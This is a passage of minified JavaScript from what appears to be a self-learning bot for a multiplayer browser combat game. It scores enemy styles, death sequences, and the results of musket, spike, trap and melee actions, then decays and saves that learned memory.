    if (!J || J === "none") return 0;
    return Math.max(-34, Math.min(34, Number(botEnemyStyleLearn[J] || 0)))
}

function botEnemyStyleSeenCount(J) {
    if (!J || J === "none") return 0;
    return Math.max(0, Math.min(3000, Number(botEnemyStyleSeen[J] || 0)))
}

function botAdjustEnemyStyleLearn(J, Q, Y = 1) {
    if (!J || J === "none" || !Q) return !1;
    let $ = botEnemyStyleLearnBias(J), H = botEnemyStyleSeenCount(J), F = Number(Y);
    if (!Number.isFinite(F) || F <= 0) F = 1;
    let G = Math.max(0, 1.26 - H * .00024), q = Q > 0 ? 1 : -1, b0 = q < 0 ? BOT_LEARN_FAIL_BONUS : 1,
        K = Math.abs(Q) * .46 * F * (1 + G * .8 + Math.max(0, -botFightOutcomeEma) * .46 + Math.max(0, botDangerLearn - 5) * .045) * BOT_LEARN_INTENSITY * b0,
        B = q * K, W = Math.max(-34, Math.min(34, $ + B));
    if (Math.abs(W) < .03) {
        if (!$ && !botEnemyStyleSeen[J]) return !1;
        delete botEnemyStyleLearn[J], delete botEnemyStyleSeen[J];
        return !0
    }
    if (Math.abs(W - $) < .003) return !1;
    botEnemyStyleLearn[J] = W, botEnemyStyleSeen[J] = Math.max(0, Math.min(3000, H + 1));
    return !0
}

function botEnemyActionFromItem(J, Q = !1) {
    if (!J) return Q ? "trap" : "sword";
    let Y = String(J);
    if (Y.includes("Bat")) return "bat";
    if (Y.includes("Sniper")) return "sniper";
    if (Y.includes("Musket")) return "musket";
    if (Y.includes("Trap")) return "trap";
    if (Y.includes("Spike") || Y.includes("Toxic") || Y.includes("Stinger")) return "spike";
    if (Y.includes("Apple") || Y.includes("Cookie")) return "heal";
    if (Y.includes("Sword")) return "sword";
    if (Y.includes("Hammer") || Y.includes("Axe")) return Q ? "trap" : "sword";
    return Q ? "trap" : "sword"
}

function botEnemyStyleKey(J, Q = null, Y = null, $ = null, H = null) {
    if (!J || !J.target) return "none";
    let F = J.target.item ? J.target.item.name || "" : "",
        G = Y !== null ? !!Y : F.includes("Musket"),
        q = $ !== null ? !!$ : F.includes("Sword") || F.includes("Bat") || F.includes("Hammer"),
        K = H !== null ? !!H : !!(J.target.item && J.target.item.isFood),
        B = Q !== null ? !!Q : botEnemyNearTrap(J, 62),
        W = J.dist < 130 ? "d0" : J.dist < 240 ? "d1" : J.dist < 360 ? "d2" : "d3",
        M = (J.target.health || 1) < .36 ? "h0" : (J.target.health || 1) < .72 ? "h1" : "h2";
    return (G ? "ranged" : q ? "melee" : "utility") + "|" + W + "|" + M + "|" + (B ? "t1" : "t0") + "|" + (K ? "f1" : "f0") + "|" + (J.target.isSnow ? "s1" : "s0")
}

function botDeathEnemyWeaponClass(J) {
    if (!J) return "u";
    let Q = String(J);
    if (Q.includes("Musket")) return "r";
    if (Q.includes("Sword")) return "s";
    if (Q.includes("Bat")) return "b";
    if (Q.includes("Trap")) return "t";
    if (Q.includes("Spike") || Q.includes("Toxic") || Q.includes("Stinger")) return "p";
    if (Q.includes("Bomb") || Q.includes("Nuke")) return "x";
    if (Q.includes("Hammer") || Q.includes("Axe")) return "h";
    if (Q.includes("Apple") || Q.includes("Cookie")) return "f";
    return "u"
}

function botDeathStepKey(J = {}) {
    let Q = J.action || "none", Y = Number(J.dist);
    if (!Number.isFinite(Y)) Y = 999;
    let $ = Number(J.hp);
    if (!Number.isFinite($)) $ = 1;
    let H = Number(J.ehp);
    if (!Number.isFinite(H)) H = 1;
    let F = Y < 90 ? "d0" : Y < 170 ? "d1" : Y < 280 ? "d2" : "d3",
        G = $ < .35 ? "h0" : $ < .55 ? "h1" : $ < .8 ? "h2" : "h3",
        q = H < .3 ? "e0" : H < .65 ? "e1" : "e2",
        K = J.enemyWeap || "u", B = J.inTrap ? "t1" : "t0", W = J.enemyTrapped ? "et1" : "et0",
        M = J.explosive ? "x1" : "x0", N = J.stuck ? "s1" : "s0", O = J.water ? "w1" : "w0",
        b0 = J.holdingFood ? "f1" : "f0";
    return Q + "|" + F + "|" + G + "|" + q + "|" + K + "|" + B + "|" + W + "|" + M + "|" + N + "|" + O + "|" + b0
}

function botDeathRiskForStep(J) {
    if (!J) return 0;
    let Q = Number(botDeathStepLearn[J] || 0), Y = Number(botDeathStepSeen[J] || 0);
    if (!Number.isFinite(Q) || Q <= 0) return 0;
    if (!Number.isFinite(Y) || Y < 0) Y = 0;
    let $ = 1 + Math.min(1.4, Y * .0017);
    return Math.max(0, Math.min(78, Q * $))
}

function botRecordDeathStep(Q, J, Y = "none", $ = {}) {
    if (!A) return;
    if (Q - botLastDeathTraceAt < 72) return;
    botLastDeathTraceAt = Q;
    let H = J && J.target ? J.target : null, F = H && H.item ? H.item.name || "" : "", G = {
        action: Y || "none",
        dist: J && Number.isFinite(J.dist) ? J.dist : 999,
        hp: A.health || 1,
        ehp: H ? H.health || 1 : 1,
        enemyWeap: botDeathEnemyWeaponClass(F),
        inTrap: !!$.inTrap,
        enemyTrapped: !!$.enemyTrapped,
        explosive: !!$.explosive,
        stuck: !!$.stuck,
        water: !!$.water,
        holdingFood: !!$.holdingFood
    }, q = botDeathStepKey(G);
    botDeathTrace.push({at: Q, key: q, action: G.action});
    if (botDeathTrace.length > 240) botDeathTrace.shift()
}

function botDeathRiskForCurrent(J, Q = "none", Y = {}) {
    if (!A || !J) return 0;
    let $ = J.target && J.target.item ? J.target.item.name || "" : "", H = botDeathStepKey({
        action: Q || "none",
        dist: Number.isFinite(J.dist) ? J.dist : 999,
        hp: A.health || 1,
        ehp: J.target ? J.target.health || 1 : 1,
        enemyWeap: botDeathEnemyWeaponClass($),
        inTrap: !!Y.inTrap,
        enemyTrapped: !!Y.enemyTrapped,
        explosive: !!Y.explosive,
        stuck: !!Y.stuck,
        water: !!Y.water,
        holdingFood: !!Y.holdingFood
    });
    return botDeathRiskForStep(H)
}

function botLearnFromDeath(Q) {
    if (!botDeathTrace || botDeathTrace.length === 0) return;
    let J = botDeathTrace.filter((Y) => Q - Y.at <= 6200);
    if (J.length === 0) J = botDeathTrace.slice(Math.max(0, botDeathTrace.length - 20));
    if (J.length === 0) return;
    try {
        let Y = J.slice(Math.max(0, J.length - 10)).map(($, H) => H + 1 + ":" + String($.key || "")).join(" -> ");
        console.log("[bot death steps]", Y)
    } catch (Y) {
    }
    let Y = !1, $ = J.length;
    for (let H = 0; H < J.length; H++) {
        let F = J[H];
        if (!F || !F.key) continue;
        let G = Math.max(0, Math.min(140, Number(botDeathStepLearn[F.key] || 0))), q = Math.max(0, Math.min(7000, Number(botDeathStepSeen[F.key] || 0))),
            K = (H + 1) / $, B = 0.9 + K * 2.4, W = H >= $ - 2 ? 1.7 : H >= $ - 5 ? 1.35 : 1.05, M = Math.max(.34, 1 - q * .0011),
            N = Math.max(0, Math.min(140, G + B * W * M * 1.35 * BOT_LEARN_INTENSITY * BOT_LEARN_FAIL_BONUS));
        if (Math.abs(N - G) > .002) botDeathStepLearn[F.key] = N, Y = !0;
        let O = Math.max(0, Math.min(7000, q + 1));
        if (O !== q) botDeathStepSeen[F.key] = O, Y = !0;
        let P = String(F.key || ""), X = P.split("|"), U = X[0] || "none", L = X[4] || "u", b0 = X[5] === "t1",
            b1 = X[7] === "x1", b2 = X[8] === "s1", b3 = X[9] === "w1", b4 = Math.max(0.9, Math.min(6.6, B * (H >= $ - 3 ? 1.35 : 1)));
        if (U && U !== "none") {
            let b5 = -(1.15 + K * 1.8) * (b0 || b1 || b2 || b3 ? 1.25 : 1) * BOT_LEARN_FAIL_BONUS;
            if (botAdjustActionMemory("pvp|a:" + U, b5, Q)) Y = !0;
            if (botAdjustUtilityLearn("pvp|a:" + U, -1, Math.max(.85, b4 * .7))) Y = !0
        }
        if (b3) {
            if (botAdjustUtilityLearn("pvp|a:boost", -2, b4)) Y = !0;
            if (botAdjustUtilityLearn("pvp|a:spike", -1, Math.max(.85, b4 * .78))) Y = !0;
            let b5 = botDangerLearn;
            botDangerLearn = Math.min(40, botDangerLearn + (H >= $ - 3 ? 2 : 1));
            if (botDangerLearn !== b5) Y = !0
        }
        if (b2) {
            if (botAdjustUtilityLearn("pvp|a:boost", -2, Math.max(.85, b4 * .94))) Y = !0;
            if (U === "trap" || U === "spike") if (botAdjustUtilityLearn("pvp|a:" + U, -2, Math.max(.85, b4 * .92))) Y = !0
        }
        if (b0 && (U === "trap" || U === "spike")) if (botAdjustUtilityLearn("pvp|a:" + U, -2, Math.max(.85, b4))) Y = !0;
        if (b1) {
            if (botAdjustHazardTypeLearn("tnt", H >= $ - 2 ? 3 : 2)) Y = !0;
            if (botAdjustHazardTypeLearn("nuke", H >= $ - 2 ? 4 : 2)) Y = !0;
            if (botAdjustHazardTypeLearn("cannon", H >= $ - 3 ? 2 : 1)) Y = !0;
            if (botAdjustUtilityLearn("pvp|a:boost", -2, Math.max(.85, b4 * 1.08))) Y = !0
        }
        if (L === "r") {
            if (botAdjustHazardTypeLearn("sniper", H >= $ - 3 ? 2 : 1)) Y = !0
        } else if (L === "x") if (botAdjustHazardTypeLearn("tnt", 1)) Y = !0
    }
    if ($ >= 3) {
        let H = Math.max(1, Math.min(6, 1 + $ * .24));
        if (botAdjustUtilityLearn("pvp|plan:" + (botPlan || "balanced"), -2, H)) Y = !0;
        if (botAdjustUtilityLearn("pvp", -1, Math.max(.85, H * .76))) Y = !0
    }
    botDeathTrace = [];
    if (Y) botSaveSpikeMemory()
}

function botContinuousMemoryTick(Q) {
    if (Q - botLastMemorySweepAt < 700) return;
    botLastMemorySweepAt = Q;
    let J = !1;
    if (botNNDirty && Q - botLastMemorySaveAt > 1400) botNNDirty = !1, J = !0;
    for (let Y in botEnemySkill) {
        let $ = Number(botEnemySkill[Y] || 0), H = $;
        if (!Number.isFinite($)) {
            delete botEnemySkill[Y], J = !0;
            continue
        }
        if ($ > 0) $ = Math.max(0, $ - .0072); else if ($ < 0) $ = Math.min(0, $ + .0056);
        if (Math.abs($) < .05) {
            if (Y in botEnemySkill) delete botEnemySkill[Y], J = !0
        } else if (Math.abs($ - H) > .001) botEnemySkill[Y] = $, J = !0
    }
    for (let Y in botEnemyStyleSeen) {
        let $ = Number(botEnemyStyleSeen[Y] || 0);
        if (!Number.isFinite($) || $ <= 0) {
            if (Y in botEnemyStyleSeen) delete botEnemyStyleSeen[Y], J = !0;
            continue
        }
        $ = Math.max(0, $ - .12);
        if ($ <= 0) delete botEnemyStyleSeen[Y], J = !0; else botEnemyStyleSeen[Y] = $, J = !0
    }
    for (let Y in botEnemyStyleLearn) {
        let $ = Number(botEnemyStyleLearn[Y] || 0), H = botEnemyStyleSeenCount(Y);
        if (!Number.isFinite($)) {
            delete botEnemyStyleLearn[Y], J = !0;
            continue
        }
        let F = H > 0 ? BOT_STYLE_MEMORY_DECAY_ACTIVE : BOT_STYLE_MEMORY_DECAY_IDLE, G = $ * F;
        if (Math.abs(G) < .03) {
            delete botEnemyStyleLearn[Y], J = !0;
            continue
        }
        if (Math.abs(G - $) > .001) botEnemyStyleLearn[Y] = G, J = !0
    }
    if (botDeathTrace.length > 0) {
        let Y = botDeathTrace.length;
        botDeathTrace = botDeathTrace.filter(($) => Q - $.at <= 14000);
        if (botDeathTrace.length !== Y) J = !0
    }
    if (Q - botDeathMemorySweepAt > 2000) {
        botDeathMemorySweepAt = Q;
        for (let Y in botDeathStepLearn) {
            let $ = Number(botDeathStepLearn[Y] || 0), H = Number(botDeathStepSeen[Y] || 0);
            if (!Number.isFinite($) || $ <= 0) {
                if (Y in botDeathStepLearn) delete botDeathStepLearn[Y], J = !0;
                continue
            }
            if (!Number.isFinite(H) || H < 0) H = 0;
            let F = H > 0 ? BOT_DEATH_MEMORY_DECAY_ACTIVE : BOT_DEATH_MEMORY_DECAY_IDLE, G = $ * F;
            if (Math.abs(G) < .05) {
                delete botDeathStepLearn[Y], delete botDeathStepSeen[Y], J = !0;
                continue
            }
            if (Math.abs(G - $) > .001) botDeathStepLearn[Y] = G, J = !0
        }
        for (let Y in botDeathStepSeen) {
            if (Y in botDeathStepLearn) continue;
            let $ = Number(botDeathStepSeen[Y] || 0);
            if (!Number.isFinite($) || $ <= 0) {
                if (Y in botDeathStepSeen) delete botDeathStepSeen[Y], J = !0;
                continue
            }
            let H = Math.max(0, $ - .12);
            if (H <= 0) delete botDeathStepSeen[Y], J = !0; else if (H !== $) botDeathStepSeen[Y] = H, J = !0
        }
    }
    if (botActionPending.length > 0) {
        let Y = botActionPending.length;
        botActionPending = botActionPending.filter(($) => Q - ($.at || 0) <= 6000);
        if (botActionPending.length !== Y) J = !0
    }
    if (Q - botActionSweepAt > 1600) {
        botActionSweepAt = Q;
        let Y = Object.keys(botActionMemory);
        for (let $ = 0; $ < Y.length; $++) {
            let H = Y[$], F = botActionMemory[H];
            if (!F || typeof F !== "object") {
                if (H in botActionMemory) delete botActionMemory[H], J = !0;
                continue
            }
            let G = Number(F.score), q = Number(F.seen), K = Number(F.win), B = Number(F.lose), W = Number(F.lastAt);
            if (!Number.isFinite(G)) G = 0;
            if (!Number.isFinite(q) || q < 0) q = 0;
            if (!Number.isFinite(K) || K < 0) K = 0;
            if (!Number.isFinite(B) || B < 0) B = 0;
            if (!Number.isFinite(W) || W < 0) W = 0;
            let M = q > 0 ? BOT_ACTION_MEMORY_DECAY_SEEN : BOT_ACTION_MEMORY_DECAY_IDLE, N = Math.max(-40, Math.min(40, G * M));
            if (Math.abs(N) < .03 && q <= 1 && K <= 0 && B <= 0) {
                delete botActionMemory[H], J = !0;
                continue
            }
            if (Math.abs(N - G) > .001) F.score = N, J = !0;
            if (Math.max(0, Math.min(6000, q)) !== q) F.seen = Math.max(0, Math.min(6000, q)), J = !0;
            if (Math.max(0, Math.min(6000, K)) !== K) F.win = Math.max(0, Math.min(6000, K)), J = !0;
            if (Math.max(0, Math.min(6000, B)) !== B) F.lose = Math.max(0, Math.min(6000, B)), J = !0;
            if (Math.max(0, Math.min(9e13, W)) !== W) F.lastAt = Math.max(0, Math.min(9e13, W)), J = !0
        }
        let $ = Object.keys(botActionMemory);
        if ($.length > BOT_ACTION_MEMORY_MAX_KEYS) {
            $.sort((H, F) => {
                let G = botActionMemory[H] || {}, q = botActionMemory[F] || {}, K = (Number(G.lastAt) || 0) - (Number(q.lastAt) || 0);
                if (K !== 0) return K;
                let B = Math.abs(Number(G.score) || 0) * (.4 + (Number(G.seen) || 0) * .02),
                    W = Math.abs(Number(q.score) || 0) * (.4 + (Number(q.seen) || 0) * .02);
                return B - W
            });
            let H = $.length - BOT_ACTION_MEMORY_MAX_KEYS;
            for (let F = 0; F < H; F++) {
                if ($[F] in botActionMemory) delete botActionMemory[$[F]], J = !0
            }
        }
    }
    if (Q - botMinimaxCacheAt > 900) {
        botMinimaxCacheAt = Q;
        let Y = Object.keys(botMinimaxCache);
        if (Y.length > 0) for (let $ = 0; $ < Y.length; $++) {
            let H = Y[$], F = botMinimaxCache[H];
            if (!F || typeof F !== "object") {
                delete botMinimaxCache[H];
                continue
            }
            let G = Number(F.at) || 0;
            if (Q - G > 1800) delete botMinimaxCache[H]
        }
        let $ = Object.keys(botMinimaxCache);
        if ($.length > 1800) {
            $.sort((H, F) => (Number((botMinimaxCache[H] || {}).at) || 0) - (Number((botMinimaxCache[F] || {}).at) || 0));
            let H = $.length - 1800;
            for (let F = 0; F < H; F++) if ($[F] in botMinimaxCache) delete botMinimaxCache[$[F]]
        }
    }
    if (Q - botMinimaxSweepAt > 1600) {
        botMinimaxSweepAt = Q;
        let Y = Object.keys(botMinimaxMemory);
        for (let $ = 0; $ < Y.length; $++) {
            let H = Y[$], F = botMinimaxMemory[H];
            if (!F || typeof F !== "object") {
                if (H in botMinimaxMemory) delete botMinimaxMemory[H], J = !0;
                if (H in botMinimaxSeen) delete botMinimaxSeen[H], J = !0;
                continue
            }
            let G = Number(F.score), q = Number(F.seen), K = Number(F.win), B = Number(F.lose), W = Number(F.lastAt);
            if (!Number.isFinite(G)) G = 0;
            if (!Number.isFinite(q) || q < 0) q = 0;
            if (!Number.isFinite(K) || K < 0) K = 0;
            if (!Number.isFinite(B) || B < 0) B = 0;
            if (!Number.isFinite(W) || W < 0) W = 0;
            let M = q > 0 ? BOT_MINIMAX_MEMORY_DECAY_SEEN : BOT_MINIMAX_MEMORY_DECAY_IDLE, N = Math.max(-40, Math.min(40, G * M));
            if (Math.abs(N) < .03 && q <= 1 && K <= 0 && B <= 0) {
                delete botMinimaxMemory[H];
                if (H in botMinimaxSeen) delete botMinimaxSeen[H];
                J = !0;
                continue
            }
            if (Math.abs(N - G) > .001) F.score = N, J = !0;
            if (Math.max(0, Math.min(8000, q)) !== q) F.seen = Math.max(0, Math.min(8000, q)), J = !0;
            if (Math.max(0, Math.min(6000, K)) !== K) F.win = Math.max(0, Math.min(6000, K)), J = !0;
            if (Math.max(0, Math.min(6000, B)) !== B) F.lose = Math.max(0, Math.min(6000, B)), J = !0;
            if (Math.max(0, Math.min(9e13, W)) !== W) F.lastAt = Math.max(0, Math.min(9e13, W)), J = !0;
            let O = Math.max(0, Math.min(8000, Number(botMinimaxSeen[H] || 0)));
            if (O > 0) {
                let b0 = Math.max(0, O - .12);
                if (b0 <= 0) delete botMinimaxSeen[H], J = !0; else if (Math.abs(b0 - O) > .001) botMinimaxSeen[H] = b0, J = !0
            }
        }
        let $ = Object.keys(botMinimaxMemory);
        if ($.length > BOT_MINIMAX_MEMORY_MAX_KEYS) {
            $.sort((H, F) => {
                let G = botMinimaxMemory[H] || {}, q = botMinimaxMemory[F] || {}, K = (Number(G.lastAt) || 0) - (Number(q.lastAt) || 0);
                if (K !== 0) return K;
                let B = Math.abs(Number(G.score) || 0) * (.35 + (Number(G.seen) || 0) * .02),
                    W = Math.abs(Number(q.score) || 0) * (.35 + (Number(q.seen) || 0) * .02);
                return B - W
            });
            let H = $.length - BOT_MINIMAX_MEMORY_MAX_KEYS;
            for (let F = 0; F < H; F++) if ($[F] in botMinimaxMemory) {
                delete botMinimaxMemory[$[F]];
                if ($[F] in botMinimaxSeen) delete botMinimaxSeen[$[F]];
                J = !0
            }
        }
    }
    if (J && Q - botLastMemorySaveAt > 1200) botSaveSpikeMemory()
}

function botRecordMusketShot(Q, J, Y = "none") {
    if (!J || !J.target || J.target.id === void 0) return;
    if (Q - botMusketShotAt < 90) return;
    botMusketShotAt = Q, botMusketEvalTargetId = J.target.id, botMusketEvalTargetHealth = J.target.health || 1, botMusketEvalUntil = Q + Math.max(260, Math.min(620, 240 + J.dist * .42)), botMusketEvalContext = Y && Y !== "none" ? Y : "pvp", botMusketEvalDist = Number.isFinite(J.dist) ? J.dist : 0
}

function botLearnFromMusket(Q) {
    if (!botMusketEvalUntil || Q < botMusketEvalUntil) return;
    let J = botEnemyById(botMusketEvalTargetId), Y = J && J.target ? J.target.health || 1 : 1, $ = Math.max(0, botMusketEvalTargetHealth - Y),
        H = !!(J && J.target && $ > .008), F = !1, G = botMusketAimLearn, q = Math.max(.9, Math.min(4.8, 1.04 + Math.max(0, botMusketEvalDist - 170) / 175 + (botMusketFailStreak > 0 ? botMusketFailStreak * .09 : 0))),
        K = botMusketEvalContext && botMusketEvalContext !== "none" ? botMusketEvalContext : "pvp";
    if (H) {
        botMusketAimLearn = Math.min(24, botMusketAimLearn + ($ > .02 ? 2 : 1)), botMusketFailStreak = Math.max(0, botMusketFailStreak - 1);
        if (botAdjustUtilityLearn(K + "|a:musket", 2, q + $ * 40)) F = !0
    } else {
        botMusketAimLearn = Math.max(-24, botMusketAimLearn - 2), botMusketFailStreak = Math.min(18, botMusketFailStreak + 1);
        if (botAdjustUtilityLearn(K + "|a:musket", -3, q + botMusketFailStreak * .24)) F = !0;
        if (botAdjustUtilityLearn(K, -1, Math.max(.85, q * .72))) F = !0;
        let B = botCombatLearn;
        botCombatLearn = Math.max(-34, botCombatLearn - 1);
        if (botCombatLearn !== B) F = !0
    }
    if (botMusketAimLearn !== G) F = !0;
    botMusketEvalUntil = 0, botMusketEvalTargetId = -1, botMusketEvalTargetHealth = 1, botMusketEvalContext = "", botMusketEvalDist = 0;
    if (F) botSaveSpikeMemory()
}

function botLearnFromSpike(Q) {
    if (!botSpikeEvalUntil || Q < botSpikeEvalUntil) return;
    let J = botEnemyById(botSpikeEvalTargetId), Y = J && J.target ? J.target.health || 1 : 1, $ = botSpikeLearn,
        botSpikeVisionLock = !botScreenVisionEnabled || botVisionHasLock(Q, J),
        H = !!(J && J.target && Y < botSpikeEvalTargetHealth - 0.012 && botSpikeVisionLock), F = !1, G = Math.max(0, botSpikeEvalTargetHealth - Y),
        q = Math.max(.8, Math.min(3.6, .95 + G * 46));
    if (botStatBump(H ? "spikeSuccess" : "spikeFail", 1)) F = !0;
    if (H) botSpikeLearn = Math.min(24, botSpikeLearn + (G > .02 ? 2 : 1)); else {
        botSpikeLearn = Math.max(-24, botSpikeLearn - (G < .006 ? 2 : 1));
        botTrapSpikeStep = (botTrapSpikeStep + 1) % 12
    }
    if (!botSpikeVisionLock) {
        let B = botSpikeLearn;
        botSpikeLearn = Math.max(-24, botSpikeLearn - 1);
        if (botSpikeLearn !== B) F = !0;
        if (botAdjustUtilityLearn(botSpikeEvalContext + "|vision", -1, Math.max(.95, q * .85))) F = !0
    }
    if (botSpikeLearn !== $) F = !0;
    if (botAdjustUtilityLearn(botSpikeEvalContext, H ? 2 : -2, q)) F = !0;
    botSpikeEvalUntil = 0, botSpikeEvalTargetId = -1, botSpikeEvalTargetHealth = 1, botSpikeEvalContext = "";
    if (F) botSaveSpikeMemory()
}

function botLearnFromTrap(Q) {
    if (!botTrapEvalUntil || Q < botTrapEvalUntil) return;
    let J = botEnemyById(botTrapEvalTargetId), Y = J && J.target ? J.target.health || 1 : 1,
        botTrapVisionLock = !botScreenVisionEnabled || botVisionHasLock(Q, J),
        $ = !!(J && botEnemyNearTrap(J, 62) && botTrapVisionLock),
        H = !!($ || J && J.target && Y < botTrapEvalTargetHealth - 0.015 && botTrapVisionLock),
        F = botTrapLearn, G = !1, q = Math.max(0, botTrapEvalTargetHealth - Y),
        K = Math.max(.8, Math.min(3.4, .95 + q * 40 + ($ ? .35 : 0)));
    if (botStatBump(H ? "trapSuccess" : "trapFail", 1)) G = !0;
    if (H) botTrapLearn = Math.min(24, botTrapLearn + ($ || q > .016 ? 2 : 1)); else botTrapLearn = Math.max(-24, botTrapLearn - (q < .004 ? 2 : 1));
    if (!botTrapVisionLock) {
        let B = botTrapLearn;
        botTrapLearn = Math.max(-24, botTrapLearn - 1);
        if (botTrapLearn !== B) G = !0;
        if (botAdjustUtilityLearn(botTrapEvalContext + "|vision", -1, Math.max(.95, K * .85))) G = !0
    }
    if (botTrapLearn !== F) G = !0;
    if (botAdjustUtilityLearn(botTrapEvalContext, H ? -2 : 2, K)) G = !0;
    botTrapEvalUntil = 0, botTrapEvalTargetId = -1, botTrapEvalTargetHealth = 1, botTrapEvalContext = "";
    if (G) botSaveSpikeMemory()
}

function botLearnFromFight(Q, J, Y = "none", $ = "none", H0 = "none") {
    if (!A || !J || !J.target || J.target.id === void 0) return;
    let H = J.target.id, F = J.target.health || 1, G = A.health || 1;
    if (botFightTargetId !== H) {
        botFightTargetId = H, botFightPrevEnemyHealth = F, botFightPrevSelfHealth = G, botFightLastLearnAt = Q, botFightUnderperformSince = 0, botFightMistakeLearnAt = 0, botFightSuccessStreak = 0, botFightFailStreak = 0, botContinuousDamageTargetId = H, botContinuousDamageAccum = 0, botContinuousDamageStreak = 0, botContinuousDamageUntil = Q, botContinuousDamageLastAt = 0, botContinuousDamageRewardAt = 0;
        return
    }
    if (Q - botFightLastLearnAt < 54) return;
    let q = Math.max(0, botFightPrevEnemyHealth - F), K = Math.max(0, botFightPrevSelfHealth - G), B = botCombatLearn, W = !1,
        botVisionLearnLock = !botScreenVisionEnabled || botVisionHasLock(Q, J);
    let enemyLearnBlend = .68;
    let M = q - K, N = 0, O0 = Math.max(-1, Math.min(1, M * 24)), P0 = botEnemySkillBias(H);
    botNNTrainFromFightOutcome(J, Q, Y, $, H0, M, q, K);
    if ($ && $ !== "none") {
        let mmStateKey = botMinimaxStateKey(botMinimaxBuildState({
            selfHp: G,
            enemyHp: F,
            dist: Number.isFinite(J.dist) ? J.dist : 220,
            botTrapPressure: botNearestTrapNearSelf(88) ? .58 : Math.max(0, botDangerLearn * .012),
            enemyTrapPressure: botEnemyNearTrap(J, 62) ? .42 : 0,
            momentum: botFightOutcomeEma,
            pressure: botNNSignedNorm(botContinuousDamageAccum * 2.1 + botContinuousDamageStreak * .04, 1),
            context: Y && Y !== "none" ? Y : "pvp",
            style: H0 && H0 !== "none" ? H0 : "none",
            plan: botPlan || "balanced",
            nnActions: Object.create(null),
            can: {sword: !0, trap: !0, spike: !0, boost: !0, bat: !0, musket: !0, heal: !0, food: !0, evade: !0}
        }));
        let mmDelta = M * 130;
        if (botMinimaxAdjustMemory(mmStateKey, $, mmDelta, Q)) W = !0;
        let mmCtx = Y && Y !== "none" ? Y : "pvp";
        if (botMinimaxAdjustMemory("ctx:" + mmCtx, $, mmDelta * .82, Q)) W = !0;
        if (H0 && H0 !== "none" && botMinimaxAdjustMemory("sty:" + H0, $, mmDelta * .6, Q)) W = !0
    }
    let b2s = K > q + .004 || K > .01 && q < .004 || M < -.004;
    if (b2s && Q - botFightMistakeLearnAt > 90) {
        botFightMistakeLearnAt = Q;
        let b2t = Math.max(1, Math.min(8.2, 1.1 + Math.max(0, K - q) * 145 + K * 65 + Math.max(0, -M) * 58)),
            b2u = Math.max(0, Math.min(1, K > 0 ? (K - q) / (K + q + .004) : 0));
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y, -1, b2t)) W = !0;
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y + "|mistake", -1, Math.max(1, b2t * .9))) W = !0;
        if ($ && $ !== "none") {
            let b2v = -1.6 - Math.min(9.4, Math.max(0, K - q) * 165 + K * 94 + b2u * 4.2);
            if (botAdjustActionMemory("pvp|a:" + $, b2v, Q)) W = !0;
            if (Y && Y !== "none" && botAdjustUtilityLearn(Y + "|a:" + $, -2, Math.max(1, b2t + .25))) W = !0
        }
        let b2w = J.target && J.target.item ? J.target.item.name || "" : "";
        if ((b2w.includes("Musket") || b2w.includes("Sniper") || b2w.includes("Gunner")) && botAdjustHazardTypeLearn("sniper", K > .02 ? 2 : 1)) W = !0;
        if (b2w.includes("Cannon") && botAdjustHazardTypeLearn("cannon", K > .02 ? 2 : 1)) W = !0;
        if (botEnemyNearTrap(J, 72) && botAdjustHazardTypeLearn("trap", 1)) W = !0
    }
    if (botContinuousDamageTargetId !== H) botContinuousDamageTargetId = H, botContinuousDamageAccum = 0, botContinuousDamageStreak = 0, botContinuousDamageUntil = Q, botContinuousDamageLastAt = 0, botContinuousDamageRewardAt = 0;
    let b2n = Q <= botContinuousDamageUntil ? .93 : .58;
    botContinuousDamageAccum = Math.max(0, botContinuousDamageAccum * b2n);
    if (q > .0016) {
        botContinuousDamageAccum = Math.min(2.2, botContinuousDamageAccum + q), botContinuousDamageStreak = Math.min(36, botContinuousDamageStreak + 1), botContinuousDamageUntil = Q + 620, botContinuousDamageLastAt = Q
    } else {
        if (K > .004 && q < .003) botContinuousDamageStreak = Math.max(0, botContinuousDamageStreak - 2); else botContinuousDamageStreak = Math.max(0, botContinuousDamageStreak - 1);
        if (Q > botContinuousDamageUntil) botContinuousDamageAccum *= .72
    }
    let b2o = Math.max(0, botContinuousDamageAccum * (1 + Math.min(1.8, botContinuousDamageStreak * .08))),
        b2p = botContinuousDamageLearn;
    if (b2o > .016 && q > .001 && Q - botContinuousDamageRewardAt > 100) {
        botContinuousDamageRewardAt = Q;
        let b2q = b2o > .09 ? 4 : b2o > .04 ? 3 : b2o > .018 ? 2 : 1,
            b2r = Math.max(1, Math.min(8.6, 1.2 + b2o * 28 + q * 58 + Math.max(0, botContinuousDamageLearn) * .04));
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y + "|chain", b2q, Math.max(1, b2r * .94))) W = !0;
        if (Y && Y !== "none" && botAdjustUtilityLearn(Y + "|dps", b2q, b2r)) W = !0;
        if (Y && Y !== "none" && $ && $ !== "none" && botAdjustUtilityLearn(Y + "|a:" + $, b2q, b2r + .24)) W = !0;
        if ($ && $ !== "none" && botAdjustActionMemory("pvp|a:" + $, 1.6 + Math.min(9.4, b2o * 92), Q)) W = !0;
        botContinuousDamageLearn = Math.min(90, botContinuousDamageLearn + (b2o > .08 ? 3 : 2))
    } else if (M < -0.009 && botContinuousDamageStreak < 3 && Q - botContinuousDamageRewardAt > 140) {
        botContinuousDamageLearn = Math.max(-30, botContinuousDamageLearn - 2), botContinuousDamageRewardAt = Q - 60
    }
    if (botContinuousDamageLearn !== b2p) W = !0;
    if (Q - botLastLearnStatsFightAt > 850) {
        botLastLearnStatsFightAt = Q;
        if (botStatBump("fightsLogged", 1)) W = !0;
        if (M > .006) {
            if (botStatBump("fightWinSamples", 1)) W = !0
        } else if (M < -.006) if (botStatBump("fightLoseSamples", 1)) W = !0
    }
    botFightOutcomeEma = Math.max(-1, Math.min(1, botFightOutcomeEma * .64 + O0 * .36));
    let b0 = Math.max(0, -botFightOutcomeEma), b1 = Math.max(.95, Math.min(3.3, 1.08 + Math.min(1.45, Math.abs(M) * 26) + b0 * .7)),
        b2 = Math.max(1, Math.min(4.2, 1.2 + Math.min(2.2, Math.abs(M) * 34) + b0 * .9)),
        b2a = Math.max(1, Math.min(4.8, b2 + Math.max(0, P0) * (.09 * enemyLearnBlend)));
    if (M > 0.024) N = 4; else if (M > 0.01) N = 3; else if (M > 0.003) N = 2; else if (M < -0.024) N = -4; else if (M < -0.01) N = -3; else if (M < -0.003) N = -2;
    if (N !== 0) botCombatLearn = Math.max(-34, Math.min(34, botCombatLearn + N));
